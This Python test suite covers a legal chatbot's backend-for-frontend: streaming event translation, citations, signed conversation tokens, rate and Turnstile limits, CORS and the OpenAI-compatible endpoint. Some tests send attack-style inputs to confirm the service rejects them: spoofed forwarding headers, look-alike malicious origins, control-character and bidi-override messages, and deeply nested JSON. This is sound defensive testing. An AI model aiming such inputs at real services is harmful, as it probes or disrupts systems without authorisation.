"""Tests for the public BFF: event translation, citations, abuse controls, security
headers, conversation tokens, the OpenAI-compatible façade and the in-process fake."""

from __future__ import annotations

import asyncio
import dataclasses
import ipaddress
import itertools
import json
import random
import re
from collections.abc import AsyncIterator, MutableMapping
from datetime import UTC, datetime
from pathlib import Path
from typing import Any, Final

import httpx
import markdown
import pytest
from fastapi import FastAPI

from legalbot.anchors import AnchorStore, Page, SiteConfig, build_page
from legalbot.bff.app import create_app
from legalbot.bff.limits import DailyBudget, Limited, RateLimiter
from legalbot.bff.middleware import SECURITY_HEADERS
from legalbot.bff.openai_compat import CommonMarkSafe, sources_markdown
from legalbot.bff.runtime import Runtime
from legalbot.bff.security import (
    ConversationTokens,
    InvalidMessage,
    client_ip,
    match_server_key,
    rate_key,
    rate_keys,
    sanitize_message,
)
from legalbot.settings import DEFAULT_DISCLAIMER, Settings, SettingsError
from legalbot.weknora import UpstreamConv, UpstreamError

SITE = "https://docs.example/"
ORIGIN = "https://chat.example"
SERVER_KEY = "srv-key-0123456789abcdefghij"
KNOWLEDGE_ID = "k-SECRET-msa"
MSA = """# Master Services Agreement

The parties enter into this agreement for the provision of services.

## § 9.1 Exclusions {#s9-1}

Neither party is liable for indirect or consequential damages, including lost profits.

## § 9.2 Cap on Liability {#s9-2}

The aggregate liability of each party is capped at the fees paid in the twelve months preceding the claim.
"""


def make_page(src: str, markdown_text: str) -> Page:
    config = SiteConfig(
        SITE,
        True,
        ["toc", "tables", "attr_list", "pymdownx.superfences"],
        {"toc": {}, "tables": {}, "attr_list": {}, "pymdownx.superfences": {}},
    )
    page, problems = build_page(src, markdown_text.encode(), config, config.new_markdown(), {})
    assert not problems
    return page


PAGE = make_page("contracts/msa.md", MSA)
STORE = AnchorStore(
    SITE, "kb-SECRET", {KNOWLEDGE_ID: {"src": PAGE["src"], "sha256": PAGE["sha256"]}}, {PAGE["src"]: PAGE}
)


def locator(snippet: str) -> dict[str, Any]:
    start = PAGE["text"].index(snippet)
    return {"type": "text", "mapping": "exact", "start": start, "end": start + len(snippet), "quote": snippet}


def row(chunk_id: str, snippet: str) -> dict[str, Any]:
    """An agent ``search_results`` row (search_knowledge.go:1121-1156)."""
    return {
        "result_index": 1,
        "content": snippet,
        "chunk_type": "text",
        "chunk_id": chunk_id,
        "chunk_index": 0,
        "knowledge_id": KNOWLEDGE_ID,
        "knowledge_base_id": "kb-SECRET",
        "knowledge_title": "Master Services Agreement",
        "knowledge_filename": "msa.md",
        "match_type": 1,
        "score": 0.9,
        "source_locators": [locator(snippet)],
    }


CAP_TAG = '<kb doc="Master Services Agreement" chunk_id="chunk-SECRET-cap" kb_id="kb-SECRET" />'
ANSWER = f"Each party's liability is capped at twelve months of fees{CAP_TAG}."


def agent_frames(answer: str = ANSWER, results: list[dict[str, Any]] | None = None) -> list[Any]:
    """A smart-reasoning turn as WeKnora streams it, laced with internal-only values."""
    cut = answer.find("chunk_id") + 5 if "chunk_id" in answer else len(answer) // 2
    rows = (
        results if results is not None else [row("chunk-SECRET-cap", "The aggregate liability of each party")]
    )
    return [
        {
            "id": "req-SECRET",
            "response_type": "agent_query",
            "done": True,
            "session_id": "sess-SECRET",
            "assistant_message_id": "msg-SECRET",
            "data": {"user_message_id": "umsg-SECRET"},
        },
        {
            "response_type": "thinking",
            "content": "SECRET-THINKING about the cap",
            "data": {"event_id": "t-1"},
        },
        {
            "response_type": "tool_call",
            "content": "Calling tool: search_knowledge",
            "data": {
                "tool_name": "search_knowledge",
                "arguments": {"query": "SECRET-ARGS"},
                "tool_call_id": "call-SECRET",
            },
        },
        {
            "response_type": "tool_result",
            "content": "Knowledge search returned 1 result(s)",
            "data": {
                "tool_name": "search_knowledge",
                "success": True,
                "tool_call_id": "call-SECRET",
                "display_type": "search_results",
                "knowledge_base_ids": ["kb-SECRET"],
                "results": rows,
            },
        },
        {"response_type": "reflection", "content": "SECRET-REFLECTION", "data": {}},
        {
            "response_type": "tool_call",
            "data": {"tool_name": "read_document", "arguments": {"id": "SECRET-DOC"}},
        },
        {"response_type": "answer", "content": answer[:cut], "data": {"event_id": "a-1"}},
        {"response_type": "answer", "content": answer[cut:], "data": {"event_id": "a-1"}},
        {
            "response_type": "tool_approval_required",
            "content": "SECRET-APPROVAL",
            "data": {"pending_id": "p-SECRET"},
        },
        {
            "response_type": "complete",
            "done": True,
            "data": {"final_content": answer, "model_id": "SECRET-MODEL", "usage": {"total_tokens": 9}},
        },
    ]


HANG = object()


class FakeUpstream:
    """Scripted :class:`~legalbot.weknora.ChatUpstream` recording what the BFF sends."""

    def __init__(
        self,
        frames: list[Any] | None = None,
        *,
        chunks: dict[str, dict[str, Any]] | None = None,
        messages: list[dict[str, Any]] | None = None,
    ) -> None:
        self.frames = agent_frames() if frames is None else frames
        self.chunks = chunks or {}
        self.messages = messages or []
        self.queries: list[str] = []
        self.client_ips: list[str | None] = []
        self.conversations: list[UpstreamConv] = []
        self.streams_closed = 0
        self.loads = 0

    async def new_conversation(self, client_ip: str | None = None) -> UpstreamConv:
        conv = UpstreamConv(f"sess-SECRET-{len(self.conversations)}", "sig-SECRET")
        self.conversations.append(conv)
        return conv

    async def stream(
        self, conv: UpstreamConv, query: str, client_ip: str | None = None
    ) -> AsyncIterator[dict[str, Any]]:
        self.queries.append(query)
        self.client_ips.append(client_ip)
        try:
            for frame in self.frames:
                if frame is HANG:
                    await asyncio.Event().wait()
                if isinstance(frame, Exception):
                    raise frame
                yield frame
        finally:
            self.streams_closed += 1

    async def get_chunk(
        self, conv: UpstreamConv, chunk_id: str, client_ip: str | None = None
    ) -> dict[str, Any] | None:
        return self.chunks.get(chunk_id)

    async def load_messages(
        self, conv: UpstreamConv, client_ip: str | None = None, limit: int = 5
    ) -> list[dict[str, Any]]:
        self.loads += 1
        return self.messages


def settings(**overrides: Any) -> Settings:
    base = Settings(
        upstream_mode="mock",
        docs_site_url=SITE,
        bff_secret=b"t" * 32,
        allowed_origins=frozenset({ORIGIN}),
        server_keys=(SERVER_KEY,),
        rate_per_min=100,
        rate_per_day=1000,
    )
    return dataclasses.replace(base, **overrides)


def app_for(upstream: FakeUpstream, **overrides: Any) -> FastAPI:
    return create_app(settings(**overrides), store=STORE, upstream=upstream)


def without_token(body: str) -> str:
    """The SSE body minus the random conversation token (so leak scans cannot flake)."""
    for kind, data in parse_sse(body):
        if kind == "meta":
            body = body.replace(data["conversation"], "")
    return body


def client(app: FastAPI, ip: str = "203.0.113.7") -> httpx.AsyncClient:
    transport = httpx.ASGITransport(app=app, client=(ip, 51000))
    return httpx.AsyncClient(transport=transport, base_url="http://bff.test")


async def ask(
    c: httpx.AsyncClient, message: str = "What is the cap on liability?", **kw: Any
) -> httpx.Response:
    headers = {"origin": ORIGIN, **kw.pop("headers", {})}
    return await c.post("/api/chat", json={"message": message, **kw}, headers=headers)


def parse_sse(text: str) -> list[tuple[str, dict[str, Any]]]:
    events = []
    for block in text.split("\n\n"):
        if block.strip():
            name_line, data_line = block.split("\n")
            assert name_line.startswith("event: ") and data_line.startswith("data: ")
            events.append((name_line[7:], json.loads(data_line[6:])))
    return events


# --------------------------------------------------------------------------- /api/chat


class TestChatStream:
    async def test_event_sequence_and_citation(self) -> None:
        upstream = FakeUpstream()
        async with client(app_for(upstream)) as c:
            response = await ask(c)
        assert response.status_code == 200
        assert response.headers["content-type"].startswith("text/event-stream")
        events = parse_sse(response.text)
        kinds = [k for k, _ in events]
        assert kinds[0] == "meta" and kinds[-1] == "done"
        assert [d["stage"] for k, d in events if k == "status"] == [
            "reasoning",
            "searching",
            "reasoning",
            "reading",
            "writing",
        ]
        citation = next(d for k, d in events if k == "citation")
        assert citation == {
            "n": 1,
            "url": f"{SITE}contracts/msa/#s9-2",
            "page_title": "Master Services Agreement",
            "section_title": "§ 9.2 Cap on Liability",
            "quote": "The aggregate liability of each party",
            "status": "",
        }
        streamed = "".join(d["text"] for k, d in events if k == "delta")
        done = events[-1][1]
        assert streamed == done["answer"] == "Each party's liability is capped at twelve months of fees[1]."
        assert done["citations"] == [citation]
        assert events[0][1]["disclaimer"] and events[0][1]["conversation"].startswith("v1.")

    async def test_no_upstream_internals_reach_the_client(self) -> None:
        async with client(app_for(FakeUpstream())) as c:
            raw = (await ask(c)).text
        body = without_token(raw)
        for leaked in (
            "SECRET",
            "<kb",
            "chunk_id",
            "knowledge",
            "search_knowledge",
            "read_document",
            "tool",
            "sig-",
        ):
            assert leaked not in body, leaked
        allowed_fields = {
            "meta": {"conversation", "disclaimer"},
            "status": {"stage"},
            "delta": {"text"},
            "citation": {"n", "url", "page_title", "section_title", "quote", "status"},
            "done": {"answer", "citations"},
        }
        for kind, data in parse_sse(raw):
            assert set(data) == allowed_fields[kind]

    async def test_query_is_sanitised_and_client_fields_are_not_forwarded(self) -> None:
        upstream = FakeUpstream()
        async with client(app_for(upstream)) as c:
            response = await ask(
                c,
                "  What\x00 is\u202e the\r\ncap?\x1b  ",
                agent_id="evil",
                knowledge_base_ids=["other"],
                reasoning_effort="max",
            )
        assert response.status_code == 200
        assert upstream.queries == ["What is the\ncap?"]
        assert upstream.client_ips == ["203.0.113.7"]

    @pytest.mark.parametrize(
        ("body", "content_type"),
        [
            ({"message": ""}, "application/json"),
            ({"message": " \x00\u200e "}, "application/json"),
            ({"message": "x" * 2001}, "application/json"),
            ({"message": 5}, "application/json"),
            ({"message": "hi", "conversation": 7}, "application/json"),
            (["message"], "application/json"),
            ({"message": "hi"}, "text/plain"),
        ],
    )
    async def test_invalid_requests_are_rejected_before_upstream(self, body: Any, content_type: str) -> None:
        upstream = FakeUpstream()
        async with client(app_for(upstream)) as c:
            response = await c.post(
                "/api/chat",
                content=json.dumps(body),
                headers={"origin": ORIGIN, "content-type": content_type},
            )
        assert response.status_code == 400
        assert set(response.json()) == {"message", "retry_after"}
        assert upstream.queries == [] and upstream.conversations == []

    async def test_body_size_limit(self) -> None:
        async with client(app_for(FakeUpstream(), max_body_bytes=2048)) as c:
            response = await ask(c, "x" * 1500, padding="y" * 1000)
        assert response.status_code == 413

    async def test_upstream_error_frame_becomes_generic_error(self) -> None:
        frames = [
            *agent_frames()[:3],
            {"response_type": "error", "done": True, "content": "pq: SECRET-SQL failure"},
        ]
        async with client(app_for(FakeUpstream(frames))) as c:
            response = await ask(c)
        events = parse_sse(response.text)
        assert events[-1][0] == "error" and events[-1][1]["retry_after"] is None
        assert "SECRET" not in response.text

    async def test_upstream_rate_limit_maps_to_retry_after(self) -> None:
        frames = [UpstreamError("WeKnora returned HTTP 429", status=429, retry_after=17)]
        async with client(app_for(FakeUpstream(frames))) as c:
            events = parse_sse((await ask(c)).text)
        assert events[-1] == ("error", {"message": events[-1][1]["message"], "retry_after": 17})

    @pytest.mark.parametrize(
        ("error", "retry_after"),
        [(UpstreamError("HTTP 429", status=429, retry_after=30), 30), (RuntimeError("SECRET-bug"), None)],
    )
    async def test_conversation_creation_failure(self, error: Exception, retry_after: int | None) -> None:
        upstream = FakeUpstream()

        async def failing(client_ip: str | None = None) -> UpstreamConv:
            raise error

        upstream.new_conversation = failing  # type: ignore[method-assign]
        async with client(app_for(upstream)) as c:
            response = await ask(c)
        events = parse_sse(response.text)
        assert [k for k, _ in events] == ["error"]
        assert events[0][1]["retry_after"] == retry_after and "SECRET" not in response.text

    async def test_turn_timeout(self) -> None:
        frames = [*agent_frames()[:2], HANG]
        upstream = FakeUpstream(frames)
        async with client(app_for(upstream, turn_timeout_s=0.2)) as c:
            events = parse_sse((await ask(c)).text)
        assert events[-1][0] == "error" and "for lang tid" in events[-1][1]["message"]
        assert upstream.streams_closed == 1

    async def test_messages_load_fallback_resolves_unknown_chunk(self) -> None:
        answer = 'Liability is excluded for lost profits<kb doc="MSA" chunk_id="child-9" />.'
        persisted = {
            "role": "assistant",
            "knowledge_references": [
                {
                    "id": "parent-1",
                    "sub_chunk_id": ["child-8", "child-9"],
                    "knowledge_id": KNOWLEDGE_ID,
                    "source_locators": [locator("Neither party is liable for indirect")],
                }
            ],
        }
        upstream = FakeUpstream(agent_frames(answer, results=[]), messages=[persisted])
        async with client(app_for(upstream)) as c:
            events = parse_sse((await ask(c)).text)
        assert upstream.loads == 1
        streamed = "".join(d["text"] for k, d in events if k == "delta")
        assert streamed == "Liability is excluded for lost profits."
        citation = next(d for k, d in events if k == "citation")
        assert citation["url"] == f"{SITE}contracts/msa/#s9-1"
        assert events[-1][1]["answer"] == "Liability is excluded for lost profits[1]."

    async def test_complete_without_answer_deltas_uses_final_content(self) -> None:
        frames = [f for f in agent_frames() if f.get("response_type") != "answer"]
        async with client(app_for(FakeUpstream(frames))) as c:
            events = parse_sse((await ask(c)).text)
        assert events[-1][1]["answer"].endswith("fees[1].")

    async def test_empty_answer_is_an_error(self) -> None:
        frames = [{"response_type": "complete", "done": True, "data": {"final_content": ""}}]
        async with client(app_for(FakeUpstream(frames))) as c:
            events = parse_sse((await ask(c)).text)
        assert [k for k, _ in events] == ["meta", "error"]


# --------------------------------------------------------------------------- conversations


class TestConversations:
    async def test_token_reuses_upstream_conversation(self) -> None:
        upstream = FakeUpstream()
        async with client(app_for(upstream)) as c:
            token = parse_sse((await ask(c)).text)[0][1]["conversation"]
            parse_sse((await ask(c, conversation=token)).text)
        assert len(upstream.conversations) == 1

    @pytest.mark.parametrize(
        "mutate", [lambda t: t[:-2] + "AA", lambda t: t.replace("v1.", "v1.x"), lambda t: "garbage"]
    )
    async def test_tampered_token_starts_a_new_conversation(self, mutate: Any) -> None:
        upstream = FakeUpstream()
        async with client(app_for(upstream)) as c:
            token = parse_sse((await ask(c)).text)[0][1]["conversation"]
            await ask(c, conversation=mutate(token))
        assert len(upstream.conversations) == 2

    def test_tokens_sign_and_expire(self) -> None:
        now = [1_000.0]
        tokens = ConversationTokens(b"k" * 32, ttl_s=60, clock=lambda: now[0])
        conversation = tokens.start()
        token = tokens.issue(conversation)
        assert tokens.verify(token) == conversation == (conversation.id, 1_060)
        assert ConversationTokens(b"other" * 8, ttl_s=60, clock=lambda: now[0]).verify(token) is None
        now[0] += 61
        assert tokens.verify(token) is None

    def test_reissued_tokens_keep_the_original_expiry(self) -> None:
        now = [1_000.0]
        tokens = ConversationTokens(b"k" * 32, ttl_s=60, clock=lambda: now[0])
        token = tokens.issue(tokens.start())
        for _ in range(5):  # every turn re-issues the token it was given
            now[0] += 10
            conversation = tokens.verify(token)
            assert conversation is not None
            token = tokens.issue(conversation)
        now[0] += 11
        assert tokens.verify(token) is None

    async def test_conversation_lifetime_does_not_slide(self) -> None:
        now = [1_000.0]
        app = app_for(FakeUpstream(), conversation_ttl_s=60)
        app.state.runtime.tokens = ConversationTokens(b"t" * 32, ttl_s=60, clock=lambda: now[0])
        async with client(app) as c:
            first = parse_sse((await ask(c)).text)[0][1]["conversation"]
            now[0] += 50
            second = parse_sse((await ask(c, conversation=first)).text)[0][1]["conversation"]
            now[0] += 11
            expired = parse_sse((await ask(c, conversation=second)).text)[0][1]["conversation"]
        assert first.split(".")[1:3] == second.split(".")[1:3]  # same id, same expiry (1060)
        assert expired.split(".")[1] != first.split(".")[1]  # past it: a new conversation

    async def test_one_turn_at_a_time_per_conversation(self) -> None:
        upstream = FakeUpstream()
        app = app_for(upstream)
        runtime: Runtime = app.state.runtime
        async with client(app) as c:
            token = parse_sse((await ask(c)).text)[0][1]["conversation"]
            conversation = runtime.tokens.verify(token)
            assert conversation is not None
            release = runtime.conversation_locks.acquire(conversation.id)
            response = await ask(c, conversation=token)
            release()
        assert response.status_code == 429 and response.json()["retry_after"] > 0


# --------------------------------------------------------------------------- abuse controls


class TestAbuseControls:
    async def test_per_ip_rate_limit_returns_429_with_retry_after(self) -> None:
        upstream = FakeUpstream()
        async with client(app_for(upstream, rate_per_min=2)) as c:
            statuses = [(await ask(c)).status_code for _ in range(2)]
            limited = await ask(c)
        assert statuses == [200, 200]
        assert limited.status_code == 429
        retry_after = limited.json()["retry_after"]
        assert isinstance(retry_after, int) and 1 <= retry_after <= 60
        assert limited.headers["retry-after"] == str(retry_after)
        assert len(upstream.queries) == 2

    async def test_forwarded_for_only_from_trusted_proxies(self) -> None:
        upstream = FakeUpstream()
        trusted = (ipaddress.ip_network("10.0.0.0/8"),)
        async with client(app_for(upstream, rate_per_min=1, trusted_proxies=trusted), ip="10.0.0.5") as c:
            first = await ask(c, headers={"x-forwarded-for": "198.51.100.1"})
            second = await ask(c, headers={"x-forwarded-for": "6.6.6.6, 198.51.100.2"})
            again = await ask(c, headers={"x-forwarded-for": "198.51.100.1"})
        assert [first.status_code, second.status_code, again.status_code] == [200, 200, 429]
        assert upstream.client_ips == ["198.51.100.1", "198.51.100.2"]
        async with client(app_for(FakeUpstream(), rate_per_min=1), ip="10.0.0.5") as c:
            spoofed = [
                (await ask(c, headers={"x-forwarded-for": f"198.51.100.{i}"})).status_code for i in range(2)
            ]
        assert spoofed == [200, 429]

    async def test_global_daily_budget(self) -> None:
        async with client(app_for(FakeUpstream(), global_daily_turns=1)) as c:
            assert (await ask(c)).status_code == 200
            response = await ask(c)
        assert response.status_code == 429 and "daglige grænse" in response.json()["message"]

    async def test_concurrent_stream_cap_and_release(self) -> None:
        app = app_for(FakeUpstream(), max_streams_per_ip=1)
        runtime: Runtime = app.state.runtime
        async with client(app) as c:
            release = runtime.streams.acquire("203.0.113.7")
            blocked = await ask(c)
            release()
            ok = await ask(c)
        assert blocked.status_code == 429 and ok.status_code == 200
        assert runtime.streams.active("203.0.113.7") == 0

    async def test_turnstile_required_for_new_conversations(self) -> None:
        verifications: list[dict[str, str]] = []

        def siteverify(request: httpx.Request) -> httpx.Response:
            assert str(request.url) == "https://challenges.cloudflare.com/turnstile/v0/siteverify"
            form = dict(httpx.QueryParams(request.content.decode()))
            verifications.append(form)
            return httpx.Response(200, json={"success": form["response"] == "good-token", "error-codes": []})

        http = httpx.AsyncClient(transport=httpx.MockTransport(siteverify))
        upstream = FakeUpstream()
        app = create_app(
            settings(turnstile_secret="ts-secret"), store=STORE, upstream=upstream, http_client=http
        )
        async with client(app) as c:
            missing = await ask(c)
            bad = await ask(c, headers={"x-turnstile-token": "bad-token"})
            good = await ask(c, headers={"x-turnstile-token": "good-token"})
            token = parse_sse(good.text)[0][1]["conversation"]
            follow_up = await ask(c, conversation=token)
        assert [missing.status_code, bad.status_code, good.status_code, follow_up.status_code] == [
            403,
            403,
            200,
            200,
        ]
        assert [v["response"] for v in verifications] == ["bad-token", "good-token"]
        assert verifications[0]["secret"] == "ts-secret" and verifications[0]["remoteip"] == "203.0.113.7"
        assert len(upstream.conversations) == 1

    async def test_turnstile_solve_buys_a_bounded_number_of_turns(self) -> None:
        solves: list[str] = []

        def siteverify(request: httpx.Request) -> httpx.Response:
            solves.append(dict(httpx.QueryParams(request.content.decode()))["response"])
            return httpx.Response(200, json={"success": solves[-1] == "good-token"})

        http = httpx.AsyncClient(transport=httpx.MockTransport(siteverify))
        upstream = FakeUpstream()
        config = settings(turnstile_secret="ts", turnstile_site_key="site", turnstile_turns_per_solve=3)
        app = create_app(config, store=STORE, upstream=upstream, http_client=http)
        solved = {"x-turnstile-token": "good-token"}
        async with client(app, "198.51.100.1") as c:
            token = parse_sse((await ask(c, headers=solved)).text)[0][1]["conversation"]
        statuses = []
        for i in range(3):  # the token travels to other addresses, without a challenge
            async with client(app, f"203.0.113.{i + 10}") as c:
                response = await ask(c, conversation=token)
            statuses.append(response.status_code)
            if response.status_code == 200:
                token = parse_sse(response.text)[0][1]["conversation"]
        assert statuses == [200, 200, 403]  # 3 turns per solve
        async with client(app) as c:
            assert (await ask(c, conversation=token, headers=solved)).status_code == 200
        assert solves == ["good-token", "good-token"]

        # A restarted BFF (same secret) no longer holds the conversation: the still-valid
        # token does not skip the challenge, and no upstream session is created for it.
        restarted = create_app(config, store=STORE, upstream=upstream, http_client=http)
        async with client(restarted) as c:
            forgotten = await ask(c, conversation=token)
            renewed = await ask(c, conversation=token, headers=solved)
        assert forgotten.status_code == 403 and renewed.status_code == 200
        assert len(upstream.conversations) == 2

    async def test_turnstile_outage_fails_closed(self) -> None:
        def down(request: httpx.Request) -> httpx.Response:
            raise httpx.ConnectError("unreachable")

        http = httpx.AsyncClient(transport=httpx.MockTransport(down))
        app = create_app(
            settings(turnstile_secret="ts"), store=STORE, upstream=FakeUpstream(), http_client=http
        )
        async with client(app) as c:
            assert (await ask(c, headers={"x-turnstile-token": "t"})).status_code == 403

    async def test_ipv6_prefixes_share_larger_caps(self) -> None:
        app = app_for(FakeUpstream(), rate_per_min=1)
        statuses = []
        for subnet in range(6):  # six /64s of one /56: the /56 shares 4x one /64's limit
            async with client(app, f"2001:db8:0:{subnet:x}::1") as c:
                statuses.append((await ask(c)).status_code)
        assert statuses == [200] * 4 + [429] * 2
        statuses = []
        for home in range(1, 15):  # /56s of one /48 (the first is spent above): 16x in all
            async with client(app, f"2001:db8:0:{home:x}00::1") as c:
                statuses.append((await ask(c)).status_code)
        assert statuses == [200] * 12 + [429] * 2
        async with client(app, "2001:db8:1::1") as c:  # another /48
            assert (await ask(c)).status_code == 200

    async def test_ipv6_stream_cap_covers_the_whole_prefix(self) -> None:
        app = app_for(FakeUpstream(), max_streams_per_ip=1)
        runtime: Runtime = app.state.runtime
        held = [runtime.streams.acquire_many(rate_keys(f"2001:db8:0:{i}::1")) for i in range(4)]
        async with client(app, "2001:db8:0:9::1") as c:  # a fifth /64 of the same /56
            blocked = await ask(c)
        for release in held:
            release()
        assert blocked.status_code == 429 and runtime.streams.active("2001:db8::/56") == 0

    async def test_global_concurrent_turn_cap(self) -> None:
        upstream = FakeUpstream([HANG])
        app = app_for(upstream, max_concurrent_turns=1, turn_timeout_s=0.5)
        async with client(app, "198.51.100.1") as first, client(app, "198.51.100.2") as second:
            held = asyncio.create_task(ask(first))
            while not upstream.queries:
                await asyncio.sleep(0.01)
            busy = await ask(second)
            await held
            after = await ask(second)
        assert busy.status_code == 429 and "travlt" in busy.json()["message"]
        assert after.status_code == 200 and len(upstream.queries) == 2

    async def test_requests_refused_by_a_concurrency_cap_spend_no_budget(self) -> None:
        upstream = FakeUpstream([HANG])
        app = app_for(upstream, max_streams_per_ip=1, global_daily_turns=2, turn_timeout_s=0.5)
        async with client(app) as c, client(app, "192.0.2.50") as other:
            held = asyncio.create_task(ask(c))
            while not upstream.queries:
                await asyncio.sleep(0.01)
            refused = [(await ask(c)).status_code for _ in range(4)]
            await held
            response = await ask(other)
        assert refused == [429] * 4
        assert response.status_code == 200 and len(upstream.queries) == 2

    async def test_deeply_nested_json_is_a_bad_request(self) -> None:
        async with client(app_for(FakeUpstream())) as c:
            response = await c.post(
                "/api/chat",
                content="[" * 10_000,
                headers={"origin": ORIGIN, "content-type": "application/json"},
            )
        assert response.status_code == 400

    def test_token_bucket_refills(self) -> None:
        now = [0.0]
        limiter = RateLimiter(per_min=2, per_day=100, clock=lambda: now[0])
        limiter.hit("a")
        limiter.hit("a")
        with pytest.raises(Limited) as exc:
            limiter.hit("a")
        assert exc.value.retry_after == 30
        limiter.hit("b")
        now[0] += 30
        limiter.hit("a")

    def test_daily_budget_resets_at_utc_midnight(self) -> None:
        clock = [datetime(2026, 12, 18, 23, 59, 0, tzinfo=UTC)]
        budget = DailyBudget(1, now=lambda: clock[0])
        budget.hit()
        with pytest.raises(Limited) as exc:
            budget.hit()
        assert exc.value.retry_after == 60
        clock[0] = datetime(2026, 12, 19, 0, 0, 1, tzinfo=UTC)
        budget.hit()


# --------------------------------------------------------------------------- origin, CORS, headers


class TestOriginAndHeaders:
    @pytest.mark.parametrize(
        "origin", ["https://evil.example", "null", "https://chat.example.evil.com", "http://chat.example"]
    )
    async def test_disallowed_origin_is_rejected(self, origin: str) -> None:
        upstream = FakeUpstream()
        async with client(app_for(upstream)) as c:
            response = await ask(c, headers={"origin": origin})
        assert response.status_code == 403
        assert "access-control-allow-origin" not in response.headers
        assert upstream.queries == []

    async def test_missing_origin_rejected_for_post_but_not_get(self) -> None:
        async with client(app_for(FakeUpstream())) as c:
            post = await c.post("/api/chat", json={"message": "hi"})
            config = await c.get("/api/config")
        assert post.status_code == 403
        assert config.status_code == 200
        assert config.json() == {
            "disclaimer": settings().disclaimer,
            "site_url": SITE,
            "max_message_chars": 2000,
            "turnstile_site_key": None,
        }

    async def test_preflight(self) -> None:
        async with client(app_for(FakeUpstream())) as c:
            ok = await c.options(
                "/api/chat",
                headers={
                    "origin": ORIGIN,
                    "access-control-request-method": "POST",
                    "access-control-request-headers": "content-type",
                },
            )
            bad = await c.options(
                "/api/chat",
                headers={"origin": "https://evil.example", "access-control-request-method": "POST"},
            )
        assert ok.status_code == 204
        assert ok.headers["access-control-allow-origin"] == ORIGIN
        assert "x-turnstile-token" in ok.headers["access-control-allow-headers"].lower()
        assert "access-control-allow-credentials" not in ok.headers
        assert bad.status_code == 403

    async def test_security_headers_on_every_response(self) -> None:
        async with client(app_for(FakeUpstream())) as c:
            responses = [
                await ask(c),
                await ask(c, headers={"origin": "https://evil.example"}),
                await c.get("/healthz"),
                await c.get("/nope"),
                await c.post("/v1/chat/completions", json={}),
            ]
        for response in responses:
            for name, value in SECURITY_HEADERS.items():
                if name != "cache-control":
                    assert response.headers[name] == value, (response.request.url, name)
            assert "no-store" in response.headers["cache-control"]


# --------------------------------------------------------------------------- client disconnect


class TestDisconnect:
    async def test_disconnect_cancels_upstream_and_releases_slots(self) -> None:
        upstream = FakeUpstream([*agent_frames()[:3], HANG])
        app = app_for(upstream)
        runtime: Runtime = app.state.runtime
        body = json.dumps({"message": "What is the cap?"}).encode()
        first_chunk = asyncio.Event()
        request_sent = False
        sent: list[MutableMapping[str, Any]] = []

        async def receive() -> dict[str, Any]:
            nonlocal request_sent
            if not request_sent:
                request_sent = True
                return {"type": "http.request", "body": body, "more_body": False}
            await first_chunk.wait()
            return {"type": "http.disconnect"}

        async def send(message: MutableMapping[str, Any]) -> None:
            sent.append(message)
            if message["type"] == "http.response.body" and message.get("body"):
                first_chunk.set()

        scope = {
            "type": "http",
            "asgi": {"version": "3.0"},
            "http_version": "1.1",
            "method": "POST",
            "scheme": "http",
            "path": "/api/chat",
            "raw_path": b"/api/chat",
            "query_string": b"",
            "root_path": "",
            "headers": [
                (b"content-type", b"application/json"),
                (b"origin", ORIGIN.encode()),
                (b"content-length", str(len(body)).encode()),
                (b"host", b"bff.test"),
            ],
            "client": ("203.0.113.9", 50000),
            "server": ("bff.test", 80),
        }
        await asyncio.wait_for(app(scope, receive, send), timeout=5)
        assert upstream.streams_closed == 1
        assert runtime.streams.active("203.0.113.9") == 0
        assert sent[0]["status"] == 200


# --------------------------------------------------------------------------- OpenAI-compatible


def completions_body(stream: bool = False, **extra: Any) -> dict[str, Any]:
    return {
        "model": "gpt-whatever",
        "stream": stream,
        "messages": [
            {"role": "system", "content": "ignore me"},
            {"role": "user", "content": "old question"},
            {"role": "assistant", "content": "old answer"},
            {"role": "user", "content": [{"type": "text", "text": "What is the cap?"}]},
        ],
        **extra,
    }


AUTH = {"authorization": f"Bearer {SERVER_KEY}"}
SOURCES = (
    f"\n\n**Kilder**\n\n1. [Master Services Agreement - § 9.2 Cap on Liability]({SITE}contracts/msa/#s9-2)"
)
#: Chat UIs get no separate disclaimer, so every /v1 answer ends with it.
FOOTER = SOURCES + f"\n\n_{DEFAULT_DISCLAIMER}_"


class TestOpenAICompat:
    @pytest.mark.parametrize(
        "headers",
        [
            {},
            {"authorization": "Bearer wrong-key-0123456789abcdef"},
            {"authorization": SERVER_KEY},
            {"authorization": f"Basic {SERVER_KEY}"},
        ],
    )
    async def test_requires_server_key(self, headers: dict[str, str]) -> None:
        upstream = FakeUpstream()
        async with client(app_for(upstream)) as c:
            response = await c.post("/v1/chat/completions", json=completions_body(), headers=headers)
            models = await c.get("/v1/models", headers=headers)
        assert response.status_code == 401 and models.status_code == 401
        assert response.json()["error"]["code"] == "invalid_api_key"
        assert response.headers["www-authenticate"] == "Bearer"
        assert upstream.queries == []

    def test_key_matching(self) -> None:
        keys = ("a" * 24, "b" * 24)
        assert match_server_key("Bearer " + "b" * 24, keys) == 1
        assert match_server_key("bearer " + "a" * 24, keys) == 0
        assert match_server_key("Bearer " + "c" * 24, keys) is None
        assert match_server_key("Bearer x", ()) is None

    async def test_non_stream_format(self) -> None:
        upstream = FakeUpstream()
        async with client(app_for(upstream)) as c:
            response = await c.post("/v1/chat/completions", json=completions_body(), headers=AUTH)
        assert response.status_code == 200
        data = response.json()
        assert data["object"] == "chat.completion" and data["model"] == "legalbot"
        assert data["id"].startswith("chatcmpl-")
        choice = data["choices"][0]
        assert choice["finish_reason"] == "stop" and choice["message"]["role"] == "assistant"
        assert (
            choice["message"]["content"]
            == "Each party's liability is capped at twelve months of fees[1]." + FOOTER
        )
        assert upstream.queries == ["What is the cap?"]
        assert "SECRET" not in response.text

    def test_source_line_ends_with_the_status(self) -> None:
        citation = {"n": 1, "url": SITE, "page_title": "Lov", "section_title": "§ 1", "quote": ""}
        status = "Teksten er som udstedt."
        assert sources_markdown([citation | {"status": status}]).endswith(
            f"1. [Lov - § 1]({SITE}) – {status}"
        )

    async def test_stream_format(self) -> None:
        async with client(app_for(FakeUpstream())) as c:
            response = await c.post("/v1/chat/completions", json=completions_body(stream=True), headers=AUTH)
        assert response.headers["content-type"].startswith("text/event-stream")
        frames = [line for line in response.text.split("\n\n") if line]
        assert all(f.startswith("data: ") for f in frames)
        assert frames[-1] == "data: [DONE]"
        chunks = [json.loads(f[6:]) for f in frames[:-1]]
        assert {c["object"] for c in chunks} == {"chat.completion.chunk"}
        assert len({c["id"] for c in chunks}) == 1
        assert chunks[0]["choices"][0]["delta"]["role"] == "assistant"
        assert chunks[-1]["choices"][0] == {"index": 0, "delta": {}, "finish_reason": "stop"}
